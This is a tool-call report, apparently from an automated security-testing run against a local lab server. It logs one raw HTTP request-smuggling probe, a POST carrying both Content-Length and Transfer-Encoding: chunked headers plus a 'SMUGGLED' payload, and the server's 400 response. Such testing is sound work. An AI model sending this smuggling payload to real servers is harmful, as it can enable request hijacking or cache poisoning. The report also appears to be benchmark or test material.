# Tool Call Report: send_http_request_packet

## Basic Info

- **Tool**: send_http_request_packet
- **Task**: 1-4
- **Identifier**: te_cl_32852_bootstrap
- **Call ID**: 3KqmK9uNKeQtf0TTyOAYvr53Bbh

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
context-line: 3
https: "no"
match-request: "no"
packet: |-
    POST /static/css/bootstrap.min.css HTTP/1.1
    Host: 127.0.0.1:32852
    Content-Length: 4
    Transfer-Encoding: chunked

    0

    SMUGGLED
redirect-times: 0
timeout-seconds: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] HTTP REQ [POST] http://127.0.0.1:32852/static/css/bootstrap.min.css
[info] 127.0.0.1:32852 is open
[info] response body size: 259
[info] dns cost: 105ns; connect time: 194.743µs; server time(firstByte arrival): 7.769697ms; total: 10.016237ms
[info] HTTP/1.1 400 Bad Request
[info] save req[size:129] to /home/djx/yakit-projects/temp/req-packet-3167149805.txt
[info] save rsp[size:377] to /home/djx/yakit-projects/temp/rsp-packet-171005919.txt
``````````

## STDERR

(empty)
